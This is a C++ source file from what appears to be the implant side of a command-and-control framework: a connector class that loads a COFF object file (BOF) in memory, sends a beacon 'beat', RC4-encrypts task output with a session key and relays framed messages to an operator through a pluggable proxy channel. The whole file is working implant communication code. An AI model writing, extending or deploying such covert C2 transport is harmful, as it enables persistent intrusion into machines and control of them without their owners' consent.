#include "ConnectorUDC2.h"
#include "Crypt.h"
#include "utils.h"

void* ConnectorUDC2::operator new(size_t sz)
{
	return MemAllocLocal(sz);
}

void ConnectorUDC2::operator delete(void* p) noexcept
{
	MemFreeLocal(&p, sizeof(ConnectorUDC2));
}

ConnectorUDC2::ConnectorUDC2()
{
	memset(&this->context, 0, sizeof(this->context));
	memset(&this->info, 0, sizeof(this->info));
}

BOOL ConnectorUDC2::SetProfile(void* profilePtr, BYTE* beatData, ULONG beatDataSize)
{
	ProfileUDC2 profile = *(ProfileUDC2*)profilePtr;
	if (!profile.bof_data || !profile.bof_data_size || !beatData || !beatDataSize)
		return FALSE;

	this->coffData = profile.bof_data;
	this->coffDataSize = profile.bof_data_size;

	this->beat = (BYTE*)MemAllocLocal(beatDataSize);
	if (!this->beat)
		return FALSE;
	memcpy(this->beat, beatData, beatDataSize);
	this->beatSize = beatDataSize;

	this->proxyRecvBuf = (BYTE*)MemAllocLocal(PROXY_RECV_BUF_SIZE);
	if (!this->proxyRecvBuf)
		return FALSE;

	return this->InitializeBof();
}

BOOL ConnectorUDC2::InitializeBof()
{
	memset(&this->info, 0, sizeof(this->info));
	this->info.version = 1;

	if (ObjectExecutePersistent((char*)"go", this->coffData, this->coffDataSize, (unsigned char*)&this->info, sizeof(this->info), &this->context) &&
		this->info.proxyCall && this->info.proxyClose) {
		this->initialized = TRUE;
		return TRUE;
	}

	ObjectCleanupPersistent(&this->context);
	memset(&this->info, 0, sizeof(this->info));
	this->initialized = FALSE;
	return FALSE;
}

BOOL ConnectorUDC2::WaitForConnection()
{
	this->connected = this->initialized && this->info.proxyCall;
	return this->connected;
}

BOOL ConnectorUDC2::IsConnected()
{
	return this->connected;
}

void ConnectorUDC2::Disconnect()
{
	this->connected = FALSE;
	this->sessionStarted = FALSE;
}

BOOL ConnectorUDC2::SendPayload(BYTE* payload, ULONG payloadSize, BYTE* sessionKey, BOOL decryptResponse)
{
	if (!this->initialized || !this->info.proxyCall || !this->proxyRecvBuf)
		return FALSE;

	ULONG frameSize = payloadSize + 4;
	BYTE* frame = (BYTE*)MemAllocLocal(frameSize);
	if (!frame)
		return FALSE;
	memcpy(frame, &payloadSize, 4);
	if (payload && payloadSize)
		memcpy(frame + 4, payload, payloadSize);

	memset(this->proxyRecvBuf, 0, PROXY_RECV_BUF_SIZE);
	int read = this->info.proxyCall((const char*)frame, (int)frameSize, (char*)this->proxyRecvBuf, PROXY_RECV_BUF_SIZE);
	MemFreeLocal((LPVOID*)&frame, frameSize);
	if (read <= 0) {
		this->recvSize = read;
		return FALSE;
	}
	if (read < 4)
		return FALSE;

	ULONG responseSize = 0;
	memcpy(&responseSize, this->proxyRecvBuf, 4);
	if (responseSize == 0 || responseSize > (ULONG)(read - 4))
		return TRUE;

	this->RecvClear();
	if (responseSize > this->allocaSize) {
		if (this->recvData && this->allocaSize)
			MemFreeLocal((LPVOID*)&this->recvData, this->allocaSize);
		this->recvData = (BYTE*)MemAllocLocal(responseSize);
		this->allocaSize = responseSize;
	}
	if (!this->recvData)
		return FALSE;

	memcpy(this->recvData, this->proxyRecvBuf + 4, responseSize);
	if (decryptResponse && sessionKey)
		DecryptRC4(this->recvData, responseSize, sessionKey, 16);
	this->recvSize = (int)responseSize;
	return TRUE;
}

void ConnectorUDC2::Exchange(BYTE* plainData, ULONG plainSize, BYTE* sessionKey)
{
	this->recvSize = 0;

	if (!this->sessionStarted) {
		if (!this->SendPayload(this->beat, this->beatSize, sessionKey, TRUE)) {
			this->connected = FALSE;
			return;
		}
		this->sessionStarted = TRUE;
		if (!plainData || !plainSize)
			return;
	}

	if (plainData && plainSize > 0) {
		EncryptRC4(plainData, plainSize, sessionKey, 16);
		if (!this->SendPayload(plainData, plainSize, sessionKey, TRUE))
			this->connected = FALSE;
	}
	else {
		if (!this->SendPayload(NULL, 0, sessionKey, TRUE))
			this->connected = FALSE;
	}
}

BYTE* ConnectorUDC2::RecvData()
{
	return this->recvData;
}

int ConnectorUDC2::RecvSize()
{
	return this->recvSize;
}

void ConnectorUDC2::RecvClear()
{
	if (this->recvData && this->allocaSize)
		memset(this->recvData, 0, this->allocaSize);
	this->recvSize = 0;
}

void ConnectorUDC2::CloseConnector()
{
	if (this->initialized && this->info.proxyClose)
		this->info.proxyClose();
	ObjectCleanupPersistent(&this->context);
	memset(&this->info, 0, sizeof(this->info));

	if (this->proxyRecvBuf)
		MemFreeLocal((LPVOID*)&this->proxyRecvBuf, PROXY_RECV_BUF_SIZE);
	if (this->recvData && this->allocaSize)
		MemFreeLocal((LPVOID*)&this->recvData, this->allocaSize);
	if (this->beat && this->beatSize)
		MemFreeLocal((LPVOID*)&this->beat, this->beatSize);

	this->initialized = FALSE;
	this->connected = FALSE;
	this->sessionStarted = FALSE;
}
